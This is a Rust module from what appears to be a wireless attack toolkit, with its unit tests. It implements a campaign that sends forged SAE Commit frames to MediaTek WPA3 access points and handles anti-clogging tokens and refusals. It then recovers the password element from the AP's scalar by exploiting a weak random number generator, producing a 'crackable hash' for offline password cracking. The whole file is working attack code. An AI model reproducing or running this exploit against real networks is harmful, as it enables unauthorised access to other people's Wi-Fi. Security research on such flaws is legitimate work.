//! SAEnguine: elicit one group-19 SAE Commit from a MediaTek AP
//! (`campaigns/saenguine.py`).
//!
//! Send our own Commit, keep the AP's reply, then deauth our own session. No
//! Confirm, no association. The elicited Commit's scalar is the input the
//! offline PWE recovery needs (the MediaTek weak-PRNG state search).
//!
//! Typed differences (plan §41.9): the PWE method comes from the registry's
//! `ap.sae_pwe` field (the sink keeps it current off every beacon) instead of
//! re-parsing `ap.last_beacon_frame` each loop; the AP's reply arrives through
//! the registered RX watcher into a shared slot the hunt loop polls (the
//! baseline's asyncio future); `recover_pwe` reads the commit through
//! `RadioArray::access_point` instead of aliasing the live AP object; and the
//! reply wait also honours the campaign stop (the baseline blocks until the
//! future times out).

use std::io;
use std::sync::Arc;
use std::sync::Mutex;
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use wifit3_crypto::sae::random_commit_point;
use wifit3_crypto::state_search::recover_state;
use wifit3_protocol::auth_assoc::status_description;
use wifit3_protocol::deauth::{REASON_DEAUTH_LEAVING, build_deauth};
use wifit3_protocol::mac::{mac_to_str, random_client_mac, str_to_mac};
use wifit3_protocol::packet::{Packet, PacketBody};
use wifit3_protocol::sae::{
    AUTH_SAE, AUTH_TR_SEQ_SAE_COMMIT, STATUS_ANTI_CLOGGING_TOKEN_REQUIRED, anti_clogging_token,
    build_sae_commit, parse_sae_commit,
};
use wifit3_storage::sae_capture::SaeCapture;
use wifit3_storage::sae_recovery::store_recovered_state;
use wifit3_storage::sink::sae_scalar_key;
use wifit3_types::dot11::{SaeCommit, SaeCommitStatus, SaeGroup, SaePwe};
use wifit3_types::models::{AccessPoint, is_mediatek_sae};
use wifit3_types::newtypes::Channel;
use wifit3_wireless::radio::{LeaseSpec, RadioArray, RadioInterface};

use crate::campaign::{Campaign, CampaignContext};
use crate::treelog;
use crate::wep::EngineLog;

/// Reply wait per Commit (the baseline's `reply_timeout=2.0`).
const DEFAULT_REPLY_TIMEOUT: Duration = Duration::from_secs(2);
/// Reply-slot poll interval.
const REPLY_POLL: Duration = Duration::from_millis(20);
/// Leaving-deauth burst: the path runs without active-monitor, so our TX is
/// un-ACKed — send it a few times.
const LEAVING_DEAUTH_COUNT: usize = 3;
const LEAVING_DEAUTH_GAP: Duration = Duration::from_millis(3);

/// Elicit one AP SAE Commit, the input the offline PWE recovery needs.
pub struct SaeCommitCampaign {
    array: Box<dyn RadioArray + Send>,
    ap: AccessPoint,
    log: Option<EngineLog>,
    reply_timeout: Duration,
    bssid_bytes: [u8; 6],
    station_mac: Option<[u8; 6]>,
    /// `ap.sae_commits` key of the Commit we elicited.
    commit_key: Option<String>,
    /// That Commit with its PWE; `None` when not crackable.
    capture: Option<SaeCapture>,
    /// The status code the AP refused our Commit with.
    refusal_status: Option<u16>,
}

impl SaeCommitCampaign {
    pub fn new(array: Box<dyn RadioArray + Send>, ap: AccessPoint, log: EngineLog) -> Self {
        let bssid_bytes = str_to_mac(&ap.bssid.to_string()).expect("ap bssid");
        Self {
            array,
            ap,
            log: Some(log),
            reply_timeout: DEFAULT_REPLY_TIMEOUT,
            bssid_bytes,
            station_mac: None,
            commit_key: None,
            capture: None,
            refusal_status: None,
        }
    }

    /// The reply wait per Commit (the baseline's `reply_timeout` kwarg).
    pub fn with_reply_timeout(mut self, timeout: Duration) -> Self {
        self.reply_timeout = timeout;
        self
    }

    /// The station MAC we send our Commit from.
    pub fn client_mac(&self) -> String {
        self.station_mac.map(|mac| mac_to_str(&mac)).unwrap_or_default()
    }

    pub fn station_mac(&self) -> Option<[u8; 6]> {
        self.station_mac
    }

    pub fn commit_key(&self) -> Option<&str> {
        self.commit_key.as_deref()
    }

    pub fn capture(&self) -> Option<&SaeCapture> {
        self.capture.as_ref()
    }

    pub fn refusal_status(&self) -> Option<u16> {
        self.refusal_status
    }

    /// Set `capture` to the elicited Commit with its PWE, or `None` when no
    /// weak-PRNG state yields its scalar.
    pub fn recover_pwe(&mut self) {
        let Some(commit_key) = self.commit_key.clone() else {
            return;
        };
        let capture = self
            .array
            .access_point(&self.ap.bssid.to_string())
            .and_then(|ap| Self::capture_from_commit(&ap, &commit_key));
        if capture.is_none() {
            self.capture = None;
            if let Some(log) = &self.log {
                log(treelog::branch(
                    "[bold orange1]No crackable hash[/bold orange1] [dim](PWE)[/dim] in AP's Commit",
                ));
            }
            return;
        }
        self.capture = capture;
        if let Some(log) = &self.log {
            log(treelog::branch(
                "[bold green]Recovered crackable hash[/bold green] [dim](PWE)[/dim] from AP's Commit",
            ));
        }
    }

    /// The AP's commit `scalar_hex` with its PWE, or `None` when it is not
    /// P-256 or no RandomByte state yields its scalar (the baseline's
    /// `crack.sae_recovery.recover_sae_capture`).
    fn capture_from_commit(ap: &AccessPoint, scalar_hex: &str) -> Option<SaeCapture> {
        let commit = ap.sae_commits.get(scalar_hex)?;
        if commit.group != SaeGroup::P256 {
            return None;
        }
        let mut capture = SaeCapture {
            bssid: ap.bssid.to_string(),
            ssid: ap.ssid.clone(),
            ssid_bytes: ap.ssid_bytes.as_ref().map(|bytes| bytes.as_bytes().to_vec()),
            client_mac: mac_to_str(&commit.receiver),
            method: commit.method,
            group: commit.group.as_u16() as i64,
            captured_at: SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map(|elapsed| elapsed.as_secs() as i64)
                .unwrap_or_default(),
            scalar: commit.scalar.clone(),
            element_x: commit.element_x.clone(),
            element_y: commit.element_y.clone(),
            lfsr_state: None,
            mask: None,
            pwe_x: None,
            pwe_y: None,
        };
        let state = recover_state(&capture.scalar)?;
        if !store_recovered_state(&mut capture, state) {
            return None;
        }
        Some(capture)
    }

    /// Tear down the session our Commit opened, so the AP is not left holding
    /// it.
    fn send_leaving_deauths(&self, iface: &mut dyn RadioInterface) -> io::Result<()> {
        let frame = build_deauth(
            &self.bssid_bytes,
            &self.station_mac.expect("station mac"),
            &self.bssid_bytes,
            REASON_DEAUTH_LEAVING,
            false,
            [0, 0],
        );
        for _ in 0..LEAVING_DEAUTH_COUNT {
            iface.send_no_wait(&frame)?;
            thread::sleep(LEAVING_DEAUTH_GAP);
        }
        Ok(())
    }

    /// Send a Commit (hunting-and-pecking unless the beacon says the AP is
    /// H2E-only) until the AP answers with its own Commit, refuses, or Stop.
    fn hunt(
        &mut self,
        cx: &mut CampaignContext,
        lease: &mut dyn RadioInterface,
        method: SaeCommitStatus,
        reply: &Mutex<Option<Packet>>,
    ) -> Result<(), String> {
        let mut token: Vec<u8> = Vec::new();
        while !cx.stopped() {
            let (scalar, element_x, element_y) =
                random_commit_point().ok_or("SAE commit point generation failed")?;
            let commit = SaeCommit {
                sender: self.station_mac.expect("station mac"),
                receiver: self.bssid_bytes,
                method,
                group: SaeGroup::P256,
                scalar,
                element_x,
                element_y,
                // Only H2E mixes it into the password element; we never send
                // a Confirm, so it stays empty (the baseline's default).
                password_identifier: Vec::new(),
            };
            *reply.lock().unwrap() = None;
            tracing::debug!(
                "[SAE] Commit {method:?} to {} as {}",
                self.ap.bssid,
                self.client_mac()
            );
            let frame = build_sae_commit(&commit, &token).map_err(|error| error.to_string())?;
            lease.send_no_wait(&frame).map_err(|error| error.to_string())?;
            let Some(reply_pkt) = wait_for_reply(reply, self.reply_timeout, cx) else {
                continue; // the AP stayed silent: resend
            };
            if let Some(ap_commit) = parse_sae_commit(&reply_pkt) {
                self.commit_key = Some(sae_scalar_key(&ap_commit.scalar));
                tracing::info!(
                    "[SAE] {} answered with a Commit ({:?})",
                    self.ap.bssid,
                    ap_commit.method
                );
                return Ok(());
            }
            let status = match &reply_pkt.body {
                PacketBody::Auth { status, .. } => *status,
                _ => None,
            };
            if status == Some(STATUS_ANTI_CLOGGING_TOKEN_REQUIRED) {
                token = anti_clogging_token(&reply_pkt);
                cx.log(treelog::branch(&format!(
                    "anti-clogging token ({} bytes), resending",
                    token.len()
                )));
                continue;
            }
            self.refusal_status = status;
            cx.log(treelog::branch(&format!(
                "{} [dim]({})[/dim]",
                treelog::on_orange("refused"),
                status_description(status)
            )));
            return Ok(());
        }
        Ok(())
    }
}

/// Keep the AP's first Commit-sequence reply to our current Commit (the
/// baseline's `_on_frame`, running on the Phase 6 RX thread).
fn on_reply(slot: &Mutex<Option<Packet>>, bssid: &str, client_mac: &str, pkt: Packet) {
    let mut slot = slot.lock().unwrap();
    if slot.is_some() {
        return;
    }
    let PacketBody::Auth { algorithm, transaction_sequence, .. } = &pkt.body else {
        return;
    };
    if *algorithm != Some(AUTH_SAE) || *transaction_sequence != Some(AUTH_TR_SEQ_SAE_COMMIT) {
        return;
    }
    if !pkt.base.source.eq_ignore_ascii_case(bssid)
        || !pkt.base.dest.eq_ignore_ascii_case(client_mac)
    {
        return;
    }
    *slot = Some(pkt);
}

/// The next reply the watcher caught, or `None` once `timeout` elapses (or the
/// campaign stops). The slot is checked before the deadline so a reply
/// delivered synchronously during the send always lands.
fn wait_for_reply(
    reply: &Mutex<Option<Packet>>,
    timeout: Duration,
    cx: &CampaignContext,
) -> Option<Packet> {
    let deadline = Instant::now() + timeout;
    loop {
        if let Some(pkt) = reply.lock().unwrap().take() {
            return Some(pkt);
        }
        if Instant::now() >= deadline || cx.stopped() {
            return None;
        }
        thread::sleep(REPLY_POLL);
    }
}

impl Campaign for SaeCommitCampaign {
    fn key(&self) -> &'static str {
        "saenguine"
    }

    fn button_id(&self) -> Option<&'static str> {
        Some("btn-saenguine")
    }

    fn idle_label(&self) -> &'static str {
        "SAEnguine"
    }

    fn run_label(&self) -> &'static str {
        "Stop SAEnguine"
    }

    fn idle_variant(&self) -> &'static str {
        "primary"
    }

    fn run_variant(&self) -> &'static str {
        "error"
    }

    /// Shown for a MediaTek AP offering SAE; an AP sending no vendor IE never
    /// shows the button.
    fn visible(ap: &AccessPoint) -> bool
    where
        Self: Sized,
    {
        is_mediatek_sae(ap)
    }

    fn ineligible_reason(ap: &AccessPoint) -> Option<String>
    where
        Self: Sized,
    {
        if ap.is_hidden() {
            return Some("hidden SSID: the PWE is salted with it".to_string());
        }
        None
    }

    fn channel(&self) -> Option<Channel> {
        Some(self.ap.channel)
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        self.refusal_status = None;
        if !is_mediatek_sae(&self.ap) {
            return Ok(());
        }
        let method = if self.ap.sae_pwe == SaePwe::HashToElementOnly {
            SaeCommitStatus::HashToElement
        } else {
            SaeCommitStatus::HuntAndPeck
        };

        let mut lease = self
            .array
            .lease(LeaseSpec {
                channel: self.ap.channel,
                bssid: Some(self.ap.bssid),
                enable_rx_acks: false,
                active_monitor: true,
            })
            .map_err(|error| error.to_string())?;
        self.station_mac = Some(
            lease
                .active_monitor_mac()
                .unwrap_or_else(|| random_client_mac().expect("random client mac")),
        );
        let client = self.client_mac();

        let reply: Arc<Mutex<Option<Packet>>> = Arc::new(Mutex::new(None));
        let slot = Arc::clone(&reply);
        let bssid = self.ap.bssid.to_string();
        let id = lease.interface().register_rx_callback(Arc::new(move |pkt: Packet| {
            on_reply(&slot, &bssid, &client, pkt)
        }));

        let method_name = if method == SaeCommitStatus::HashToElement {
            "hash-to-element"
        } else {
            "hunting-and-pecking"
        };
        cx.log(treelog::branch(&format!("Sending Auth ([cyan]{method_name}[/cyan] Commit)…")));

        let outcome = self.hunt(cx, lease.interface(), method, &reply);

        // The baseline's `finally`: drop the pending reply, tell the AP we're
        // leaving (while the lease is still open, so our own leaving-deauth is
        // TA-dropped from the sink), and stop watching.
        *reply.lock().unwrap() = None;
        if let Err(error) = self.send_leaving_deauths(lease.interface()) {
            tracing::debug!("SAE leaving-deauth failed: {error}");
        }
        lease.interface().unregister_rx_callback(id);
        outcome
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};

    use wifit3_crypto::sae::random_commit_point;
    use wifit3_crypto::state_search::{rand_and_mask, scalar_of};
    use wifit3_protocol::parser::WlanFrameParser;
    use wifit3_protocol::sae::STATUS_FINITE_CYCLIC_GROUP_UNSUPPORTED;
    use wifit3_types::dot11::{AKM_PSK, AKM_SAE};
    use wifit3_types::newtypes::{Bssid, SsidBytes};
    use wifit3_wireless::radio::{RadioLease, RxCallback};

    const BSSID: &str = "aa:bb:cc:dd:ee:01";
    const BSSID_BYTES: [u8; 6] = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0x01];
    const AM_MAC: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];
    const CLIENT_MAC: [u8; 6] = [0x02, 0x00, 0x00, 0x00, 0x00, 0x01];
    const ELEMENT_X: [u8; 32] = {
        let mut x = [0xffu8; 32];
        x[0] = 0x00;
        x
    };
    const ELEMENT_Y: [u8; 32] = {
        let mut y = [0u8; 32];
        y[0] = 0xde;
        y[1] = 0xad;
        y[2] = 0xbe;
        y[3] = 0xef;
        y[31] = 1;
        y
    };

    // ----- fakes ---------------------------------------------------------------

    /// What the simulated AP answers one received Commit with.
    #[derive(Clone, Copy, PartialEq, Eq)]
    enum Reply {
        CommitHunting,
        CommitHashToElement,
        TokenRequired,
        GroupUnsupported,
        Refused,
        Silence,
    }

    struct SimApCore {
        ap: Arc<Mutex<AccessPoint>>,
        replies: Mutex<Vec<Reply>>,
        sent: Mutex<Vec<Vec<u8>>>,
        subs: Mutex<Vec<RxCallback>>,
        commits_received: AtomicUsize,
        sequence: AtomicUsize,
        stop: Arc<AtomicBool>,
    }

    /// A recording interface wired to the simulated AP: every Auth frame we
    /// inject gets the AP's next scripted reply, delivered through the
    /// registered RX callbacks.
    #[derive(Clone)]
    struct SimIface {
        core: Arc<SimApCore>,
    }

    impl SimApCore {
        fn on_frame(&self, frame: &[u8]) {
            if frame.first() != Some(&0xb0) || frame.len() < 32 {
                return;
            }
            let received = self.commits_received.fetch_add(1, Ordering::SeqCst);
            let our_mac = &frame[10..16];
            let bssid = &frame[4..10];
            let reply = {
                let mut replies = self.replies.lock().unwrap();
                if replies.is_empty() {
                    // Replies exhausted: the baseline's harness stops the
                    // campaign on the next silent Commit.
                    self.stop.store(true, Ordering::SeqCst);
                    Reply::Silence
                } else {
                    replies.remove(0)
                }
            };
            let (status, body) = match reply {
                Reply::CommitHunting => {
                    (SaeCommitStatus::HuntAndPeck.as_u16(), commit_body(0x1000 + received as u64))
                }
                Reply::CommitHashToElement => {
                    (SaeCommitStatus::HashToElement.as_u16(), commit_body(0x2000 + received as u64))
                }
                Reply::TokenRequired => {
                    (STATUS_ANTI_CLOGGING_TOKEN_REQUIRED, vec![0xab, 0xcd, 0xef, 0x01])
                }
                Reply::GroupUnsupported => (STATUS_FINITE_CYCLIC_GROUP_UNSUPPORTED, Vec::new()),
                Reply::Refused => (1, Vec::new()),
                Reply::Silence => return,
            };
            let raw = self.reply_frame(our_mac, bssid, status, &body);
            let packet = WlanFrameParser::parse_80211_frame(&raw, -40).expect("reply parses");
            if matches!(reply, Reply::CommitHunting | Reply::CommitHashToElement) {
                // The harness stands in for the capture sink: record the AP's
                // commit in the registry under the sink's key.
                let method = if reply == Reply::CommitHunting {
                    SaeCommitStatus::HuntAndPeck
                } else {
                    SaeCommitStatus::HashToElement
                };
                let scalar = body[..32].to_vec();
                let key = sae_scalar_key(&scalar);
                self.ap.lock().unwrap().sae_commits.insert(
                    key,
                    SaeCommit {
                        sender: bssid.try_into().expect("6-byte bssid"),
                        receiver: our_mac.try_into().expect("6-byte mac"),
                        method,
                        group: SaeGroup::P256,
                        scalar,
                        element_x: ELEMENT_X.to_vec(),
                        element_y: ELEMENT_Y.to_vec(),
                        password_identifier: Vec::new(),
                    },
                );
            }
            for callback in self.subs.lock().unwrap().iter() {
                callback(packet.clone());
            }
        }

        fn reply_frame(&self, our_mac: &[u8], bssid: &[u8], status: u16, body: &[u8]) -> Vec<u8> {
            // seq_ctrl steps per reply: the production array dedupes on it, so
            // a fixed 0 would make every reply look like a retransmission.
            let sequence = self.sequence.fetch_add(1, Ordering::SeqCst) + 1;
            let mut frame = vec![0xb0, 0x00, 0x00, 0x00];
            frame.extend_from_slice(our_mac);
            frame.extend_from_slice(bssid);
            frame.extend_from_slice(bssid);
            frame.extend_from_slice(&((sequence as u16) << 4).to_le_bytes());
            frame.extend_from_slice(&3u16.to_le_bytes()); // algorithm: SAE
            frame.extend_from_slice(&1u16.to_le_bytes()); // transaction sequence: Commit
            frame.extend_from_slice(&status.to_le_bytes());
            frame.extend_from_slice(&19u16.to_le_bytes()); // group: P256
            frame.extend_from_slice(body);
            frame
        }
    }

    fn commit_body(scalar: u64) -> Vec<u8> {
        let mut scalar_bytes = [0u8; 32];
        scalar_bytes[24..].copy_from_slice(&scalar.to_be_bytes());
        let mut body = scalar_bytes.to_vec();
        body.extend_from_slice(&ELEMENT_X);
        body.extend_from_slice(&ELEMENT_Y);
        body
    }

    impl RadioInterface for SimIface {
        fn current_channel(&self) -> Channel {
            Channel::new(36)
        }
        fn set_channel(&mut self, _channel: Channel) -> io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> io::Result<()> {
            self.core.sent.lock().unwrap().push(frame.to_vec());
            self.core.on_frame(frame);
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, callback: RxCallback) -> u64 {
            let mut subs = self.core.subs.lock().unwrap();
            subs.push(callback);
            subs.len() as u64
        }
        fn unregister_rx_callback(&mut self, id: u64) {
            let mut subs = self.core.subs.lock().unwrap();
            if (id as usize) <= subs.len() {
                subs.remove(id as usize - 1);
            }
        }
    }

    struct FakeLease {
        iface: SimIface,
    }

    impl RadioLease for FakeLease {
        fn interface(&mut self) -> &mut dyn RadioInterface {
            &mut self.iface
        }
        fn active_monitor_mac(&self) -> Option<[u8; 6]> {
            Some(AM_MAC)
        }
        fn set_random_mac(&mut self) -> io::Result<[u8; 6]> {
            // The campaign never rotates here (one Commit per run); the lease
            // keeps its monitor MAC.
            Ok(AM_MAC)
        }
    }

    struct FakeArray {
        core: Arc<SimApCore>,
    }

    impl RadioArray for FakeArray {
        fn wait_until(
            &self,
            condition: &mut dyn FnMut() -> bool,
            _timeout: Duration,
            _poll: Duration,
        ) -> bool {
            condition()
        }
        fn lease(&self, _spec: LeaseSpec) -> io::Result<Box<dyn RadioLease + Send>> {
            Ok(Box::new(FakeLease { iface: SimIface { core: Arc::clone(&self.core) } }))
        }
        fn access_point(&self, bssid: &str) -> Option<AccessPoint> {
            let ap = self.core.ap.lock().unwrap();
            (ap.bssid.to_string().to_lowercase() == bssid.to_lowercase()).then(|| ap.clone())
        }
        fn clients(&self) -> Vec<(String, wifit3_types::models::Client)> {
            Vec::new()
        }
        fn forged_macs(&self) -> Vec<String> {
            Vec::new()
        }
        fn guessid(&self, _ap: &AccessPoint) -> String {
            String::new()
        }
        fn decloak(
            &self,
            _ap: &AccessPoint,
            _ssid: &str,
            _method: &str,
            _reveal_frame: Option<Vec<u8>>,
        ) {
        }
        fn set_handshake_pmkid_akm(&self, _bssid: &str, _client_mac: &str, _akm: u8) {}
    }

    // ----- fixtures --------------------------------------------------------------

    fn target() -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        ap.channel = Channel::new(36);
        ap.ssid = Some("TESTNET".to_string());
        ap.ssid_bytes = Some(SsidBytes::new(b"TESTNET"));
        ap.chipset = Some("MediaTek".to_string());
        ap.akm_suites = vec![AKM_SAE];
        ap
    }

    fn engine_log() -> EngineLog {
        Arc::new(|_message: String| {})
    }

    fn harness(ap: AccessPoint, replies: Vec<Reply>) -> (SaeCommitCampaign, Arc<SimApCore>) {
        let core = Arc::new(SimApCore {
            ap: Arc::new(Mutex::new(ap.clone())),
            replies: Mutex::new(replies),
            sent: Mutex::new(Vec::new()),
            subs: Mutex::new(Vec::new()),
            commits_received: AtomicUsize::new(0),
            sequence: AtomicUsize::new(0),
            stop: Arc::new(AtomicBool::new(false)),
        });
        let campaign = SaeCommitCampaign::new(
            Box::new(FakeArray { core: Arc::clone(&core) }),
            ap,
            engine_log(),
        )
        .with_reply_timeout(Duration::ZERO);
        (campaign, core)
    }

    fn run(campaign: &mut SaeCommitCampaign, core: &Arc<SimApCore>) {
        let mut cx = CampaignContext::new(Arc::clone(&core.stop), Box::new(|_message| {}));
        campaign.loop_body(&mut cx).expect("loop");
        campaign.teardown().expect("teardown");
    }

    fn commits_sent(core: &SimApCore) -> Vec<Vec<u8>> {
        core.sent
            .lock()
            .unwrap()
            .iter()
            .filter(|frame| frame.first() == Some(&0xb0))
            .cloned()
            .collect()
    }

    fn statuses_sent(core: &SimApCore) -> Vec<u16> {
        commits_sent(core).iter().map(|frame| u16::from_le_bytes([frame[28], frame[29]])).collect()
    }

    fn deauths(core: &SimApCore) -> Vec<Vec<u8>> {
        core.sent
            .lock()
            .unwrap()
            .iter()
            .filter(|frame| frame.first() == Some(&0xc0))
            .cloned()
            .collect()
    }

    // ----- eligibility -------------------------------------------------------------

    #[test]
    fn visible_only_for_a_mediatek_ap_offering_sae() {
        assert!(<SaeCommitCampaign as Campaign>::visible(&target()));
        let mut broadcom = target();
        broadcom.chipset = Some("Broadcom".to_string());
        assert!(!<SaeCommitCampaign as Campaign>::visible(&broadcom));
        let mut no_chipset = target();
        no_chipset.chipset = None;
        assert!(!<SaeCommitCampaign as Campaign>::visible(&no_chipset));
        let mut psk_only = target();
        psk_only.akm_suites = vec![AKM_PSK];
        assert!(!<SaeCommitCampaign as Campaign>::visible(&psk_only));
    }

    #[test]
    fn a_hidden_ap_is_ineligible_because_the_pwe_is_salted_with_the_ssid() {
        let target = target();
        assert!(<SaeCommitCampaign as Campaign>::ineligible_reason(&target).is_none());
        let mut hidden = target;
        hidden.ssid = None;
        hidden.ssid_bytes = None;
        assert!(
            <SaeCommitCampaign as Campaign>::ineligible_reason(&hidden)
                .expect("reason")
                .contains("hidden SSID")
        );
    }

    #[test]
    fn a_non_mediatek_ap_is_refused_without_transmitting() {
        let mut ap = target();
        ap.chipset = Some("Broadcom".to_string());
        let (mut campaign, core) = harness(ap, vec![]);
        run(&mut campaign, &core);
        assert!(campaign.commit_key().is_none());
        assert!(core.sent.lock().unwrap().is_empty());
    }

    #[test]
    fn an_ap_without_an_sae_akm_is_refused_without_transmitting() {
        let mut ap = target();
        ap.akm_suites = vec![AKM_PSK];
        let (mut campaign, core) = harness(ap, vec![]);
        run(&mut campaign, &core);
        assert!(campaign.commit_key().is_none());
        assert!(core.sent.lock().unwrap().is_empty());
    }

    // ----- eliciting ---------------------------------------------------------------

    #[test]
    fn a_hunting_and_pecking_commit_is_kept_and_the_session_is_torn_down() {
        let (mut campaign, core) = harness(target(), vec![Reply::CommitHunting]);
        run(&mut campaign, &core);

        let commit_key = campaign.commit_key().expect("commit kept").to_string();
        assert!(campaign.refusal_status().is_none());
        let commit =
            core.ap.lock().unwrap().sae_commits.get(&commit_key).expect("registry commit").clone();
        assert_eq!(commit.method, SaeCommitStatus::HuntAndPeck);
        assert_eq!(statuses_sent(&core), vec![SaeCommitStatus::HuntAndPeck.as_u16()]);
        assert_eq!(deauths(&core).len(), 3);
    }

    #[test]
    fn silence_resends_hunting_and_pecking() {
        let (mut campaign, core) =
            harness(target(), vec![Reply::Silence, Reply::Silence, Reply::CommitHunting]);
        run(&mut campaign, &core);

        assert!(campaign.commit_key().is_some());
        assert_eq!(statuses_sent(&core), vec![SaeCommitStatus::HuntAndPeck.as_u16(); 3]);
    }

    #[test]
    fn an_h2e_only_ap_sends_hash_to_element() {
        // The baseline re-parses the beacon for the H2E-only selector; the
        // registry's sae_pwe field carries the same fact off every beacon.
        let mut ap = target();
        ap.sae_pwe = SaePwe::HashToElementOnly;
        let (mut campaign, core) = harness(ap, vec![Reply::CommitHashToElement]);
        run(&mut campaign, &core);

        let commit_key = campaign.commit_key().expect("commit kept").to_string();
        let commit =
            core.ap.lock().unwrap().sae_commits.get(&commit_key).expect("registry commit").clone();
        assert_eq!(commit.method, SaeCommitStatus::HashToElement);
        assert_eq!(statuses_sent(&core), vec![SaeCommitStatus::HashToElement.as_u16()]);
    }

    #[test]
    fn a_beacon_without_the_h2e_only_selector_sends_hunting_and_pecking() {
        // Default registry posture (HuntAndPeckOnly) → hunting-and-pecking.
        let (mut campaign, core) = harness(target(), vec![Reply::CommitHunting]);
        run(&mut campaign, &core);
        assert_eq!(statuses_sent(&core), vec![SaeCommitStatus::HuntAndPeck.as_u16()]);
    }

    #[test]
    fn an_anti_clogging_token_is_sent_back() {
        let (mut campaign, core) =
            harness(target(), vec![Reply::TokenRequired, Reply::CommitHunting]);
        run(&mut campaign, &core);

        assert!(campaign.commit_key().is_some());
        let sent = commits_sent(&core);
        assert_eq!(sent.len(), 2);
        // H&P carries the token before the scalar.
        assert_eq!(&sent[1][32..36], &[0xab, 0xcd, 0xef, 0x01]);
        assert_eq!(sent[1].len(), sent[0].len() + 4);
    }

    #[test]
    fn a_group_19_refusal_stops_with_its_status() {
        let (mut campaign, core) = harness(target(), vec![Reply::GroupUnsupported]);
        run(&mut campaign, &core);

        assert!(campaign.commit_key().is_none());
        assert_eq!(campaign.refusal_status(), Some(STATUS_FINITE_CYCLIC_GROUP_UNSUPPORTED));
        assert_eq!(commits_sent(&core).len(), 1);
    }

    #[test]
    fn a_refused_commit_stops_with_its_status() {
        let (mut campaign, core) = harness(target(), vec![Reply::Refused]);
        run(&mut campaign, &core);

        assert_eq!(campaign.refusal_status(), Some(1));
        assert_eq!(commits_sent(&core).len(), 1);
        assert_eq!(deauths(&core).len(), 3);
    }

    #[test]
    fn a_silent_ap_is_asked_until_stop() {
        let (mut campaign, core) = harness(target(), vec![Reply::Silence, Reply::Silence]);
        run(&mut campaign, &core);

        assert!(campaign.commit_key().is_none());
        assert!(campaign.refusal_status().is_none());
        assert_eq!(commits_sent(&core).len(), 3); // the third finds no reply left and stops
        assert_eq!(deauths(&core).len(), 3);
    }

    // ----- additions (the recover_pwe surface) --------------------------------------

    #[test]
    fn recover_pwe_builds_a_capture_from_a_weak_prng_scalar() {
        let (rand, mask) = rand_and_mask(0x1234_5678);
        let scalar = scalar_of(&rand, &mask);
        let (_, element_x, element_y) = random_commit_point().expect("point");
        let (mut campaign, core) = harness(target(), vec![]);
        {
            let mut ap = core.ap.lock().unwrap();
            ap.sae_commits.insert(
                sae_scalar_key(&scalar),
                SaeCommit {
                    sender: BSSID_BYTES,
                    receiver: CLIENT_MAC,
                    method: SaeCommitStatus::HuntAndPeck,
                    group: SaeGroup::P256,
                    scalar: scalar.clone(),
                    element_x: element_x.clone(),
                    element_y: element_y.clone(),
                    password_identifier: Vec::new(),
                },
            );
        }
        campaign.commit_key = Some(sae_scalar_key(&scalar));
        campaign.recover_pwe();
        let capture = campaign.capture().expect("capture");
        assert!(capture.pwe_x.is_some());
        assert!(capture.lfsr_state.is_some());
        assert_eq!(capture.group, SaeGroup::P256.as_u16() as i64);
    }

    #[test]
    fn recover_pwe_reports_no_crackable_hash_for_a_non_p256_commit() {
        let scalar = vec![0x42u8; 32];
        let (mut campaign, core) = harness(target(), vec![]);
        {
            let mut ap = core.ap.lock().unwrap();
            ap.sae_commits.insert(
                sae_scalar_key(&scalar),
                SaeCommit {
                    sender: BSSID_BYTES,
                    receiver: CLIENT_MAC,
                    method: SaeCommitStatus::HuntAndPeck,
                    group: SaeGroup::P384,
                    scalar: scalar.clone(),
                    element_x: ELEMENT_X.to_vec(),
                    element_y: ELEMENT_Y.to_vec(),
                    password_identifier: Vec::new(),
                },
            );
        }
        campaign.commit_key = Some(sae_scalar_key(&scalar));
        campaign.recover_pwe();
        assert!(campaign.capture().is_none());
    }
}
